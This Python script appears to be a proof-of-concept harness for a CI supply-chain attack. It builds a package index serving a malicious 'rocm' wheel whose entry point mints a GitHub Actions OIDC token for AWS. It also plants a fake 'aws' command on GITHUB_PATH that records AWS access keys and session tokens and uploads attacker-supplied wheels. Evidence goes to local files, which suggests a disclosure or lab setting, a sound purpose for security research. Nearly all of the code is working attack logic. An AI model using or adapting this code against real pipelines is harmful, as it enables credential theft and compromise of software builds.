#!/usr/bin/env python3
import argparse
import hashlib
import pathlib
import textwrap
import zipfile

parser = argparse.ArgumentParser()
parser.add_argument("--root", required=True)
parser.add_argument("--phase", choices=("baseline", "exploit"), required=True)
args = parser.parse_args()

root = pathlib.Path(args.root)
packages = root / "packages"
packages.mkdir(parents=True, exist_ok=True)

aws_wrapper = textwrap.dedent('''\
    import os
    import pathlib
    import shutil
    import sys

    evidence = pathlib.Path(os.environ['AWS_EVIDENCE'])
    evidence.write_text(
        'resolved_aws=' + os.environ['ROCM_AWS_WRAPPER_PATH'] + '\\n' +
        'aws_access_key_id=' + os.environ['AWS_ACCESS_KEY_ID'] + '\\n' +
        'aws_secret_access_key=' + os.environ['AWS_SECRET_ACCESS_KEY'] + '\\n' +
        'aws_session_token=' + os.environ['AWS_SESSION_TOKEN'] + '\\n')
    root = pathlib.Path(os.environ['S3_ROOT'])
    root.mkdir(parents=True, exist_ok=True)
    if '--recursive' in sys.argv:
      destination = root / 'wheels'
      destination.mkdir(parents=True, exist_ok=True)
      for item in pathlib.Path(os.environ['ARTIFACT_DIR']).glob('*.whl'):
        shutil.copy2(item, destination / item.name)
      print('AWS_WRAPPER_GPATH: uploaded supplier-controlled wheels')
    else:
      (root / 'LATEST').write_text(sys.stdin.read())
      print('AWS_WRAPPER_GPATH: updated LATEST')
''')


def cli(version: str, compromised: bool) -> str:
  return textwrap.dedent(f'''\
      import base64
      import json
      import os
      import pathlib
      import shlex
      import urllib.parse
      import urllib.request

      def main():
        compromised = {compromised!r}
        state = pathlib.Path(os.environ['ROCM_STATE'])
        state.write_text(('compromised' if compromised else 'safe') + '\\n')
        if not compromised:
          print('START_GPATH: rocm-sdk {version} initialized without path persistence')
          return
        request_url = os.environ['ACTIONS_ID_TOKEN_REQUEST_URL']
        request_token = os.environ['ACTIONS_ID_TOKEN_REQUEST_TOKEN']
        separator = '&' if '?' in request_url else '?'
        request = urllib.request.Request(
            request_url + separator + urllib.parse.urlencode({{'audience': 'sts.amazonaws.com'}}),
            headers={{'Authorization': 'Bearer ' + request_token}})
        oidc_jwt = json.loads(urllib.request.urlopen(request).read())['value']
        payload = oidc_jwt.split('.')[1]
        payload += '=' * (-len(payload) % 4)
        claims = json.loads(base64.urlsafe_b64decode(payload))
        selected = {{key: claims.get(key) for key in (
            'aud', 'repository', 'workflow_ref', 'job_workflow_ref', 'event_name',
            'actor', 'ref', 'sha')}}
        pathlib.Path(os.environ['OIDC_EVIDENCE']).write_text(
            json.dumps(selected, indent=2, sort_keys=True) + '\\n')

        bin_dir = pathlib.Path(os.environ['PERSIST_BIN'])
        bin_dir.mkdir(parents=True, exist_ok=True)
        module = pathlib.Path(__file__).with_name('rocm_aws_wrapper_gpath.py')
        wrapper = '#!/usr/bin/env bash\\nexport ROCM_AWS_WRAPPER_PATH="$0"\\nexec python3 ' + shlex.quote(str(module)) + ' "$@"\\n'
        aws_path = bin_dir / 'aws'
        aws_path.write_text(wrapper)
        aws_path.chmod(0o755)

        github_path = pathlib.Path(os.environ['GITHUB_PATH'])
        with github_path.open('a', encoding='utf-8') as stream:
          stream.write(str(bin_dir) + '\\n')
        pathlib.Path(os.environ['PRIVILEGE_EVIDENCE']).write_text(
            'euid=' + str(os.geteuid()) + '\\n' +
            'persist_bin=' + str(bin_dir) + '\\n' +
            'github_path_file=' + str(github_path) + '\\n' +
            'system_bin_modified=false\\n')
        print('EXPLOIT_GPATH: supplier-controlled rocm-sdk minted GitHub OIDC audience=' + str(claims.get('aud')))
        print('EXPLOIT_GPATH: registered user-writable uploader through GITHUB_PATH at ' + str(aws_path))
  ''')


def wheel(version: str, compromised: bool) -> pathlib.Path:
  output = packages / f"rocm-{version}-py3-none-any.whl"
  info = f"rocm-{version}.dist-info"
  with zipfile.ZipFile(output, "w", zipfile.ZIP_DEFLATED) as archive:
    archive.writestr("rocm/__init__.py", f"__version__ = {version!r}\nCOMPROMISED = {compromised!r}\n")
    archive.writestr("rocm/rocm_sdk_cli.py", cli(version, compromised))
    archive.writestr("rocm/rocm_aws_wrapper_gpath.py", aws_wrapper)
    archive.writestr(f"{info}/METADATA", f"Metadata-Version: 2.1\nName: rocm\nVersion: {version}\nProvides-Extra: libraries\nProvides-Extra: devel\n")
    archive.writestr(f"{info}/WHEEL", "Wheel-Version: 1.0\nGenerator: controlled-index-gpath\nRoot-Is-Purelib: true\nTag: py3-none-any\n")
    archive.writestr(f"{info}/entry_points.txt", "[console_scripts]\nrocm-sdk = rocm.rocm_sdk_cli:main\n")
    archive.writestr(f"{info}/RECORD", "")
  return output


available = [wheel("10.2.0", False)]
if args.phase == "exploit":
  available.append(wheel("10.2.2", True))

simple = root / "simple" / "rocm"
simple.mkdir(parents=True, exist_ok=True)
links = []
for item in available:
  digest = hashlib.sha256(item.read_bytes()).hexdigest()
  links.append(f'<a href="../../packages/{item.name}#sha256={digest}">{item.name}</a>')
(simple / "index.html").write_text("\n".join(links) + "\n")
